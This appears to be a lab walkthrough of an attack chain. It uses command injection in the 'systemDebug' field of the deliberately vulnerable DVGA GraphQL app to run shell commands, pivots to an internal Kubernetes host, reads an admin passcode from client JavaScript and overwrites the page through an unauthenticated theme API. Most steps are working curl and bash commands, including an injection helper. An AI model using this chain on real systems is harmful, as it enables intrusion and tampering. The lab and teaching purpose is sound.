# DVGA -> Lab PulseBoard: Attack Walkthrough (Short)

This walkthrough documents an attack that follows an initial penetration test.
The pen test discovered the vulnerabilities needed to gain access to DVGA via
RCE, and recon scripts installed on it were used to find internal servers,
ports, APIs, and API misconfigurations. Once found, the sequence below uses that
information to modify a web page running on a Kubernetes cluster that is not
accessible via the internet. Now that we have access to the external DVGA and
can install scripts on it, we have access to the inside.

```
[laptop] --> DVGA (internet-exposed, GraphQL RCE) --> 192.168.1.75 (Kubernetes, internal only)
```

## 0. Setup

```bash
GRAPHQL=https://dvga.cropseyit.com/graphql
TARGET=http://192.168.1.75

# Helper: send an OS command through the systemDebug injection and print the result.
rce() {
  python3 - "$1" <<'PY' > /tmp/q.json
import json, sys
print(json.dumps({"query": "{ systemDebug(arg: %s) }" % json.dumps(sys.argv[1])}))
PY
  curl -sS --max-time 25 "$GRAPHQL" -H "Content-Type: application/json" --data @/tmp/q.json \
  | python3 -c "import json,sys; d=json.load(sys.stdin); print(d.get('data',{}).get('systemDebug') if 'data' in d else d.get('errors'))"
}
```

## 1. Find the vulnerable field (API recon)

Explanation: GraphQL has a built-in "introspection" feature that lets any client ask the server to describe its own schema — all queries, fields, and arguments — with no authentication. This step uses it to enumerate the DVGA API surface and discover the `systemDebug` field, which turns out to be unauthenticated and vulnerable. Without this step you don't know the field exists, so you don't know what to attack.

```bash
curl -sS "$GRAPHQL" -H "Content-Type: application/json" -d \
  '{"query":"{ __schema { queryType { fields { name } } } }"}' | python3 -m json.tool
```

## 2. RCE via `systemDebug` (the break-in)

Explanation: OS command injection (CWE-78). The resolver runs `/bin/sh -c "ps <arg>"` with no sanitization and no auth, so prefixing the arg with `>/dev/null 2>&1; ` swallows the `ps` noise and gives clean output. This is arbitrary command execution as user `dvga` inside the container — the foothold into the internal network.

```bash
rce '>/dev/null 2>&1; id'
# uid=1000(dvga) gid=1000(dvga) groups=1000(dvga)

rce '>/dev/null 2>&1; hostname; cat /etc/hostname'
# 239632fa9830  (hostname IS the container id — this is a container, not a VM)
```

## 3. Recon the internal target from inside the container

Explanation: from inside the container we can reach the Kubernetes-hosted app on `192.168.1.75`, which the internet cannot. The theme API responds unauthenticated, and the client JS ships the admin passcode — confirming the API never checks credentials.

```bash
rce '>/dev/null 2>&1; curl -sS http://192.168.1.75/api/v1/theme'

rce '>/dev/null 2>&1; curl -sS http://192.168.1.75/app.js | grep -i -A2 passcode'
```

## 4. Modify the web page

Explanation: broken function-level authorization (CWE-862). The theme API accepts any unauthenticated POST and overwrites site-wide state — including arbitrary properties (mass-assignment style). The internal page is changed without a shell on the server.

```bash
rce '>/dev/null 2>&1; curl -sS -X POST http://192.168.1.75/api/v1/theme \
     -H "Content-Type: application/json" -d '"'"'{"bg_color":"#0000ff"}'"'"' \
     -w "\nHTTP %{http_code}\n"'
# HTTP 200
```

## 5. Verify

Explanation: read-only GET from the laptop confirms the change. The `updated_by` field shows the container's egress IP (`192.168.1.101`), proving the write came through the compromised DVGA container, not the laptop.

```bash
curl -sS "$TARGET/api/v1/theme" | python3 -m json.tool
```